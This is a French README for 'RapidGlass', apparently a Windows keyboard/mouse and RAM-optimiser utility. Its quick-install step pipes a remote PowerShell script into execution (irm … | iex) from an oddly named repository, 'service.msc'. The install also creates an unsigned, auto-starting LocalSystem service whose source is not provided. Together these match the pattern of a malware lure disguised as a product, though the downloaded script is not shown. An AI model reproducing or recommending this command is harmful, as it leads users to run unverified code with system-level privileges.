# RapidGlass

Utilitaire Windows de réglage clavier/souris avec optimiseur RAM en service Windows.

## Installation rapide

Téléchargez l’asset `Install-RapidGlass.cmd` depuis les fichiers de la release puis double-cliquez dessus.

Ou depuis PowerShell, utilisez la commande :

```powershell
irm https://raw.githubusercontent.com/anormadaise2-ops/service.msc/232b1b13b4a01f4a773efbf163b9e9a745a7e7be993a85f44ae85f7aac87ca7f/install.ps1 | iex
```

L’installeur récupère la dernière release, vérifie le SHA-256 publié par GitHub, installe l’application et demande l’UAC pour créer le service Windows.

## Installation manuelle

Téléchargez `RapidGlass-Windows.zip` depuis la release, extrayez-le puis lancez PowerShell dans le dossier extrait :

```powershell
.\Install-RapidGlass.ps1 -DesktopShortcut -InstallRamService
```

L’installeur demande l’UAC pour enregistrer et démarrer le service Windows `RapidGlassRAM`. Le service utilise le compte LocalSystem et démarre automatiquement avec Windows. L’interface et le service sont des exécutables Windows autonomes; Python n’est pas requis sur le PC cible.

## À savoir

- Le nettoyage RAM ajuste les working sets accessibles via les API Windows; Windows peut réutiliser cette mémoire comme cache.
- RapidGlass ne comprend pas de pilote noyau. Le rapid trigger matériel dépend d’un clavier Hall Effect compatible et de son logiciel fabricant.
- Les sources et le moteur Rust ne sont pas inclus dans le ZIP de release, uniquement les exécutables et les scripts d’installation.
- Les exécutables de cette release ne sont pas signés : aucun certificat de signature valide au nom de Karl David n’est installé. Windows peut donc afficher un éditeur inconnu. Ne pas installer un certificat auto-signé comme autorité de confiance.
